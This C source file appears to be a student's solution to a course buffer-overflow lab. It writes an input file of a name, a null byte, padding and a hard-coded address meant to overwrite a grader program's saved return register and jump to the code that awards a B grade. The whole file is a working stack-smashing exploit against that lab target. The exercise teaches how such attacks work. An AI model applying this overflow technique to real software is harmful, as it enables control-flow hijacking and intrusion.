/*--------------------------------------------------------------------*/
/* createdataB.c                                                      */
/* Authors: Vikram Kakaria, Saurish Srivastava                        */
/*--------------------------------------------------------------------*/

/* Produces a file called dataB with the student name, a nullbyte,
padding to overrun the stack, and the address of the instruction
in main to get a B, the latter of which will overwrite getName's
stored x30. */

#include <stdlib.h>
#include <stdio.h>

/* The main function has the purpose of attacking the grader
program with input data that is written (mode "w") to a
file by the name of dataB. The file will contain the input data
and specifically has an address written for a B grade.

The main function returns EXIT_SUCCESS unless the
file dataB cannot be opened (NULL), in which case the main
function returns EXIT_FAILURE. */

int main(void)
{
    unsigned long ulGradeB = 0x400890;
    /* Create file named "dataB" in "w" mode */
    FILE *file = fopen("dataB", "w");

    /* If file cannot be opened/NULL return EXIT_FAILURE */
    if (file == NULL)
        return EXIT_FAILURE;

    /* 15 bytes from name + null byte */
    fprintf(file, "Vikram/Saurish");
    fprintf(file, "%c", '\0');

    /* Need 33 more bytes of padding to overrun stack */
    fprintf(file, "VSVSVSVSVSVSVSVSVSVSVSVSVSVSVSVSV");

    /* Address of instruction in main to get a B grade
    Start at the beginning of the grade = 'B' portion
    of the text memory map, documented in memorymap file. */
    fwrite(&ulGradeB, sizeof(unsigned long), 1, file);

    /* Close and return success from main function */
    fclose(file);
    return EXIT_SUCCESS;
}
